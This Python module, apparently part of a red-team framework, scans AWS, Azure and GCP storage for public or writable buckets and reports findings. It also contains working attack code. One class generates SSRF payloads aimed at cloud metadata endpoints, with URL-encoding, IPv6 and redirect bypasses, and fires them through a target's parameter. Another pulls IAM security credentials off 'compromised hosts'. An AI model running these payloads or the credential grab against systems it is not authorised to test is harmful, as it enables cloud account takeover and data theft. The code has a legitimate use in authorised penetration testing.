#!/usr/bin/env python3
"""
A-TIER CLOUD SECURITY TESTING MODULE
AWS, Azure, and GCP security assessment framework.

Features:
- S3 bucket enumeration and misconfiguration detection
- Azure blob storage scanning
- GCP bucket scanning
- IAM policy analysis
- Serverless function testing
- Cloud metadata service exploitation
- Instance profile enumeration

Author: Red Team Framework
Classification: Professional Use Only
"""

import asyncio
import json
import re
import time
import xml.etree.ElementTree as ET
from typing import Dict, List, Any, Optional, Tuple
from dataclasses import dataclass, field
from enum import Enum
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor

from redteam_framework.core.logger import logger

# Optional imports
try:
    import aiohttp
    AIOHTTP_AVAILABLE = True
except ImportError:
    AIOHTTP_AVAILABLE = False

try:
    import requests
    REQUESTS_AVAILABLE = True
except ImportError:
    REQUESTS_AVAILABLE = False

try:
    import boto3
    from botocore.exceptions import ClientError, NoCredentialsError
    BOTO3_AVAILABLE = True
except ImportError:
    BOTO3_AVAILABLE = False


class CloudProvider(Enum):
    """Cloud service providers."""
    AWS = "aws"
    AZURE = "azure"
    GCP = "gcp"
    DIGITAL_OCEAN = "digitalocean"


class FindingSeverity(Enum):
    """Finding severity levels."""
    CRITICAL = "critical"
    HIGH = "high"
    MEDIUM = "medium"
    LOW = "low"
    INFO = "info"


@dataclass
class CloudFinding:
    """Represents a cloud security finding."""
    provider: CloudProvider
    resource_type: str
    resource_id: str
    severity: FindingSeverity
    title: str
    description: str
    evidence: Dict = field(default_factory=dict)
    remediation: str = ""
    
    def to_dict(self) -> Dict:
        return {
            'provider': self.provider.value,
            'resource_type': self.resource_type,
            'resource_id': self.resource_id,
            'severity': self.severity.value,
            'title': self.title,
            'description': self.description,
            'evidence': self.evidence,
            'remediation': self.remediation
        }


# ==================== S3 BUCKET SCANNER ====================

class S3BucketScanner:
    """
    AWS S3 bucket enumeration and misconfiguration detection.
    """
    
    # Common bucket name patterns
    BUCKET_PATTERNS = [
        "{company}", "{company}-backup", "{company}-backups",
        "{company}-data", "{company}-files", "{company}-assets",
        "{company}-dev", "{company}-staging", "{company}-prod",
        "{company}-logs", "{company}-uploads", "{company}-static",
        "{company}-public", "{company}-private", "{company}-internal",
        "{company}-config", "{company}-secrets", "{company}-keys",
        "backup-{company}", "data-{company}", "files-{company}",
    ]
    
    # S3 regions
    REGIONS = [
        "us-east-1", "us-east-2", "us-west-1", "us-west-2",
        "eu-west-1", "eu-west-2", "eu-central-1",
        "ap-southeast-1", "ap-southeast-2", "ap-northeast-1"
    ]
    
    def __init__(self):
        self.findings: List[CloudFinding] = []
        self.discovered_buckets: List[Dict] = []
    
    async def enumerate_buckets(self, company_name: str, 
                               additional_words: List[str] = None) -> List[Dict]:
        """Enumerate S3 buckets for a company."""
        if not AIOHTTP_AVAILABLE:
            return []
        
        words = [company_name.lower()]
        if additional_words:
            words.extend([w.lower() for w in additional_words])
        
        # Generate bucket names to check
        bucket_names = set()
        for word in words:
            for pattern in self.BUCKET_PATTERNS:
                bucket_names.add(pattern.format(company=word))
            bucket_names.add(word)
        
        logger.info(f"Checking {len(bucket_names)} potential bucket names")
        
        results = []
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=10)
        ) as session:
            tasks = [self._check_bucket(session, name) for name in bucket_names]
            completed = await asyncio.gather(*tasks, return_exceptions=True)
            
            for result in completed:
                if isinstance(result, dict) and result.get('exists'):
                    results.append(result)
                    self.discovered_buckets.append(result)
        
        logger.info(f"Found {len(results)} accessible buckets")
        return results
    
    async def _check_bucket(self, session: aiohttp.ClientSession, 
                           bucket_name: str) -> Dict:
        """Check if a bucket exists and its permissions."""
        result = {
            'name': bucket_name,
            'exists': False,
            'public_read': False,
            'public_write': False,
            'listable': False,
            'region': None
        }
        
        # Check bucket existence
        url = f"https://{bucket_name}.s3.amazonaws.com"
        
        try:
            async with session.head(url) as resp:
                if resp.status == 200:
                    result['exists'] = True
                    result['public_read'] = True
                    result['region'] = resp.headers.get('x-amz-bucket-region', 'us-east-1')
                elif resp.status == 403:
                    result['exists'] = True
                    result['region'] = resp.headers.get('x-amz-bucket-region', 'us-east-1')
                elif resp.status == 404:
                    return result
                
                if result['exists']:
                    # Try to list bucket contents
                    await self._check_listable(session, bucket_name, result)
                    # Try to write
                    await self._check_writable(session, bucket_name, result)
        except:
            pass
        
        # Report findings
        if result['exists']:
            self._report_findings(result)
        
        return result
    
    async def _check_listable(self, session: aiohttp.ClientSession, 
                             bucket_name: str, result: Dict):
        """Check if bucket contents are listable."""
        url = f"https://{bucket_name}.s3.amazonaws.com"
        
        try:
            async with session.get(url) as resp:
                if resp.status == 200:
                    content = await resp.text()
                    if '<ListBucketResult' in content:
                        result['listable'] = True
                        # Parse contents
                        try:
                            root = ET.fromstring(content)
                            ns = {'s3': 'http://s3.amazonaws.com/doc/2006-03-01/'}
                            keys = root.findall('.//s3:Key', ns)
                            result['file_count'] = len(keys)
                            result['sample_files'] = [k.text for k in keys[:10]]
                        except:
                            pass
        except:
            pass
    
    async def _check_writable(self, session: aiohttp.ClientSession, 
                             bucket_name: str, result: Dict):
        """Check if bucket is writable."""
        url = f"https://{bucket_name}.s3.amazonaws.com/test-{int(time.time())}.txt"
        
        try:
            async with session.put(url, data=b'test') as resp:
                if resp.status in [200, 201]:
                    result['public_write'] = True
                    # Try to delete our test file
                    await session.delete(url)
        except:
            pass
    
    def _report_findings(self, bucket: Dict):
        """Report security findings for a bucket."""
        if bucket.get('public_write'):
            self.findings.append(CloudFinding(
                provider=CloudProvider.AWS,
                resource_type='S3 Bucket',
                resource_id=bucket['name'],
                severity=FindingSeverity.CRITICAL,
                title='Publicly Writable S3 Bucket',
                description=f"Bucket {bucket['name']} allows public write access",
                evidence={'bucket': bucket},
                remediation='Disable public write access in bucket policy'
            ))
        
        if bucket.get('listable'):
            self.findings.append(CloudFinding(
                provider=CloudProvider.AWS,
                resource_type='S3 Bucket',
                resource_id=bucket['name'],
                severity=FindingSeverity.HIGH,
                title='Publicly Listable S3 Bucket',
                description=f"Bucket {bucket['name']} allows public listing of contents",
                evidence={'bucket': bucket, 'file_count': bucket.get('file_count', 0)},
                remediation='Disable public list access in bucket policy'
            ))
        elif bucket.get('public_read'):
            self.findings.append(CloudFinding(
                provider=CloudProvider.AWS,
                resource_type='S3 Bucket',
                resource_id=bucket['name'],
                severity=FindingSeverity.MEDIUM,
                title='Publicly Accessible S3 Bucket',
                description=f"Bucket {bucket['name']} is publicly accessible",
                evidence={'bucket': bucket},
                remediation='Review bucket access policy'
            ))


# ==================== AZURE BLOB SCANNER ====================

class AzureBlobScanner:
    """
    Azure Blob Storage enumeration and misconfiguration detection.
    """
    
    CONTAINER_PATTERNS = [
        "{company}", "{company}-backup", "{company}-data",
        "backup", "data", "files", "uploads", "assets",
        "public", "static", "media", "images"
    ]
    
    def __init__(self):
        self.findings: List[CloudFinding] = []
        self.discovered_containers: List[Dict] = []
    
    async def enumerate_storage(self, company_name: str, 
                               storage_accounts: List[str] = None) -> List[Dict]:
        """Enumerate Azure blob storage."""
        if not AIOHTTP_AVAILABLE:
            return []
        
        # Generate storage account names to check
        account_names = storage_accounts or self._generate_account_names(company_name)
        
        results = []
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=10)
        ) as session:
            for account in account_names:
                containers = await self._enumerate_account(session, account, company_name)
                results.extend(containers)
        
        return results
    
    def _generate_account_names(self, company: str) -> List[str]:
        """Generate potential storage account names."""
        company_clean = re.sub(r'[^a-z0-9]', '', company.lower())[:20]
        return [
            company_clean,
            f"{company_clean}storage",
            f"{company_clean}data",
            f"{company_clean}files",
            f"{company_clean}backup",
            f"storage{company_clean}",
        ]
    
    async def _enumerate_account(self, session: aiohttp.ClientSession, 
                                 account: str, company: str) -> List[Dict]:
        """Enumerate containers in a storage account."""
        results = []
        
        for pattern in self.CONTAINER_PATTERNS:
            container = pattern.format(company=company.lower())
            url = f"https://{account}.blob.core.windows.net/{container}?restype=container&comp=list"
            
            try:
                async with session.get(url) as resp:
                    if resp.status == 200:
                        content = await resp.text()
                        result = {
                            'account': account,
                            'container': container,
                            'public': True,
                            'listable': '<EnumerationResults' in content
                        }
                        results.append(result)
                        self.discovered_containers.append(result)
                        
                        if result['listable']:
                            self.findings.append(CloudFinding(
                                provider=CloudProvider.AZURE,
                                resource_type='Blob Container',
                                resource_id=f"{account}/{container}",
                                severity=FindingSeverity.HIGH,
                                title='Publicly Listable Azure Blob Container',
                                description=f"Container {container} in {account} is publicly listable",
                                evidence=result,
                                remediation='Disable public access or set private ACL'
                            ))
                    elif resp.status == 403:
                        # Exists but not public
                        results.append({
                            'account': account,
                            'container': container,
                            'public': False,
                            'exists': True
                        })
            except:
                pass
        
        return results


# ==================== GCP BUCKET SCANNER ====================

class GCPBucketScanner:
    """
    Google Cloud Storage bucket enumeration.
    """
    
    def __init__(self):
        self.findings: List[CloudFinding] = []
        self.discovered_buckets: List[Dict] = []
    
    async def enumerate_buckets(self, company_name: str, 
                               project_ids: List[str] = None) -> List[Dict]:
        """Enumerate GCP buckets."""
        if not AIOHTTP_AVAILABLE:
            return []
        
        # Generate bucket names
        bucket_names = self._generate_bucket_names(company_name, project_ids or [])
        
        results = []
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=10)
        ) as session:
            for bucket in bucket_names:
                result = await self._check_bucket(session, bucket)
                if result.get('exists'):
                    results.append(result)
        
        return results
    
    def _generate_bucket_names(self, company: str, projects: List[str]) -> List[str]:
        """Generate potential bucket names."""
        names = [
            company.lower(),
            f"{company.lower()}-backup",
            f"{company.lower()}-data",
            f"{company.lower()}-uploads",
            f"{company.lower()}-assets",
        ]
        
        for project in projects:
            names.extend([
                project,
                f"{project}-backup",
                f"{project}-data",
            ])
        
        return names
    
    async def _check_bucket(self, session: aiohttp.ClientSession, 
                           bucket_name: str) -> Dict:
        """Check GCP bucket accessibility."""
        result = {
            'name': bucket_name,
            'exists': False,
            'public': False,
            'listable': False
        }
        
        url = f"https://storage.googleapis.com/{bucket_name}"
        
        try:
            async with session.get(url) as resp:
                if resp.status == 200:
                    result['exists'] = True
                    result['public'] = True
                    
                    content = await resp.text()
                    if '<ListBucketResult' in content or 'Contents' in content:
                        result['listable'] = True
                        
                        self.findings.append(CloudFinding(
                            provider=CloudProvider.GCP,
                            resource_type='GCS Bucket',
                            resource_id=bucket_name,
                            severity=FindingSeverity.HIGH,
                            title='Publicly Accessible GCP Bucket',
                            description=f"Bucket {bucket_name} is publicly accessible",
                            evidence=result,
                            remediation='Review bucket IAM permissions'
                        ))
                elif resp.status == 403:
                    result['exists'] = True
        except:
            pass
        
        return result


# ==================== CLOUD METADATA SERVICE ====================

class MetadataServiceExploiter:
    """
    Cloud metadata service exploitation for SSRF attacks.
    """
    
    # Metadata service endpoints
    METADATA_URLS = {
        CloudProvider.AWS: [
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "http://169.254.169.254/latest/user-data",
            "http://169.254.169.254/latest/dynamic/instance-identity/document",
        ],
        CloudProvider.GCP: [
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://169.254.169.254/computeMetadata/v1/instance/",
            "http://169.254.169.254/computeMetadata/v1/project/",
        ],
        CloudProvider.AZURE: [
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            "http://169.254.169.254/metadata/identity/oauth2/token",
        ],
        CloudProvider.DIGITAL_OCEAN: [
            "http://169.254.169.254/metadata/v1/",
            "http://169.254.169.254/metadata/v1/id",
        ]
    }
    
    @classmethod
    def get_ssrf_payloads(cls, provider: CloudProvider = None) -> List[str]:
        """Get SSRF payloads for metadata service exploitation."""
        payloads = []
        
        providers = [provider] if provider else list(CloudProvider)
        
        for p in providers:
            for url in cls.METADATA_URLS.get(p, []):
                payloads.append(url)
                # URL encoding bypass
                payloads.append(url.replace('.', '%2e'))
                # IPv6 bypass
                payloads.append(url.replace('169.254.169.254', '[::ffff:169.254.169.254]'))
                # Redirect bypass
                payloads.append(url.replace('http://', 'http://169.254.169.254@'))
        
        return payloads
    
    async def exploit_ssrf(self, ssrf_url: str, parameter: str) -> List[Dict]:
        """Attempt to exploit SSRF to access metadata service."""
        if not AIOHTTP_AVAILABLE:
            return []
        
        results = []
        payloads = self.get_ssrf_payloads()
        
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=10)
        ) as session:
            for payload in payloads:
                test_url = ssrf_url.replace(f"{parameter}=", f"{parameter}={payload}")
                
                try:
                    headers = {}
                    if 'google' in payload or 'computeMetadata' in payload:
                        headers['Metadata-Flavor'] = 'Google'
                    
                    async with session.get(test_url, headers=headers) as resp:
                        if resp.status == 200:
                            content = await resp.text()
                            
                            # Check for metadata indicators
                            indicators = [
                                'ami-id', 'instance-id', 'security-credentials',
                                'computeMetadata', 'project-id', 'oauth2/token'
                            ]
                            
                            for indicator in indicators:
                                if indicator in content:
                                    results.append({
                                        'payload': payload,
                                        'response': content[:500],
                                        'indicator': indicator
                                    })
                                    break
                except:
                    pass
        
        return results


# ==================== CLOUD INSTANCE ENUMERATION ====================

class CloudInstanceEnumerator:
    """
    Enumerate cloud instance metadata from compromised hosts.
    """
    
    async def get_aws_metadata(self) -> Dict:
        """Get AWS instance metadata (run from within AWS)."""
        if not AIOHTTP_AVAILABLE:
            return {}
        
        metadata = {}
        base_url = "http://169.254.169.254/latest/meta-data/"
        
        endpoints = [
            'instance-id', 'instance-type', 'ami-id', 'local-ipv4',
            'public-ipv4', 'public-hostname', 'security-groups',
            'iam/security-credentials/'
        ]
        
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=2)
        ) as session:
            for endpoint in endpoints:
                try:
                    async with session.get(base_url + endpoint) as resp:
                        if resp.status == 200:
                            content = await resp.text()
                            metadata[endpoint] = content
                            
                            # Get IAM credentials if role exists
                            if endpoint == 'iam/security-credentials/' and content:
                                role_name = content.strip()
                                creds_url = f"{base_url}iam/security-credentials/{role_name}"
                                async with session.get(creds_url) as creds_resp:
                                    if creds_resp.status == 200:
                                        metadata['iam_credentials'] = await creds_resp.json()
                except:
                    pass
        
        return metadata
    
    async def get_gcp_metadata(self) -> Dict:
        """Get GCP instance metadata."""
        if not AIOHTTP_AVAILABLE:
            return {}
        
        metadata = {}
        base_url = "http://metadata.google.internal/computeMetadata/v1/"
        
        endpoints = [
            'instance/id', 'instance/name', 'instance/zone',
            'instance/machine-type', 'instance/network-interfaces/',
            'project/project-id', 'instance/service-accounts/'
        ]
        
        headers = {'Metadata-Flavor': 'Google'}
        
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=2)
        ) as session:
            for endpoint in endpoints:
                try:
                    async with session.get(base_url + endpoint, headers=headers) as resp:
                        if resp.status == 200:
                            content = await resp.text()
                            metadata[endpoint] = content
                except:
                    pass
        
        return metadata


# ==================== MAIN CLOUD SECURITY TESTER ====================

class CloudSecurityTester:
    """
    A-Tier Cloud Security Testing Framework.
    """
    
    def __init__(self):
        self.s3_scanner = S3BucketScanner()
        self.azure_scanner = AzureBlobScanner()
        self.gcp_scanner = GCPBucketScanner()
        self.metadata_exploiter = MetadataServiceExploiter()
        self.instance_enum = CloudInstanceEnumerator()
        
        self.findings: List[CloudFinding] = []
    
    async def full_scan(self, company_name: str, 
                       providers: List[CloudProvider] = None) -> Dict:
        """Run comprehensive cloud security scan."""
        providers = providers or [CloudProvider.AWS, CloudProvider.AZURE, CloudProvider.GCP]
        
        results = {
            'company': company_name,
            'scan_time': time.time(),
            's3_buckets': [],
            'azure_containers': [],
            'gcp_buckets': [],
            'findings': []
        }
        
        if CloudProvider.AWS in providers:
            logger.info("Scanning AWS S3...")
            results['s3_buckets'] = await self.s3_scanner.enumerate_buckets(company_name)
            self.findings.extend(self.s3_scanner.findings)
        
        if CloudProvider.AZURE in providers:
            logger.info("Scanning Azure Blob Storage...")
            results['azure_containers'] = await self.azure_scanner.enumerate_storage(company_name)
            self.findings.extend(self.azure_scanner.findings)
        
        if CloudProvider.GCP in providers:
            logger.info("Scanning GCP Storage...")
            results['gcp_buckets'] = await self.gcp_scanner.enumerate_buckets(company_name)
            self.findings.extend(self.gcp_scanner.findings)
        
        results['findings'] = [f.to_dict() for f in self.findings]
        
        # Summary
        total_findings = len(self.findings)
        critical = len([f for f in self.findings if f.severity == FindingSeverity.CRITICAL])
        high = len([f for f in self.findings if f.severity == FindingSeverity.HIGH])
        
        logger.info(f"Cloud scan complete: {total_findings} findings ({critical} critical, {high} high)")
        
        return results
    
    async def test_ssrf_to_cloud(self, url: str, param: str) -> List[Dict]:
        """Test SSRF vulnerability for cloud metadata access."""
        return await self.metadata_exploiter.exploit_ssrf(url, param)
    
    async def enumerate_from_instance(self, provider: CloudProvider) -> Dict:
        """Enumerate metadata from within cloud instance."""
        if provider == CloudProvider.AWS:
            return await self.instance_enum.get_aws_metadata()
        elif provider == CloudProvider.GCP:
            return await self.instance_enum.get_gcp_metadata()
        return {}
    
    def export_results(self, format: str = 'json') -> str:
        """Export scan findings."""
        data = {
            'findings': [f.to_dict() for f in self.findings],
            'summary': {
                'total': len(self.findings),
                'by_severity': {
                    s.value: len([f for f in self.findings if f.severity == s])
                    for s in FindingSeverity
                }
            }
        }
        
        if format == 'json':
            return json.dumps(data, indent=2)
        return str(data)
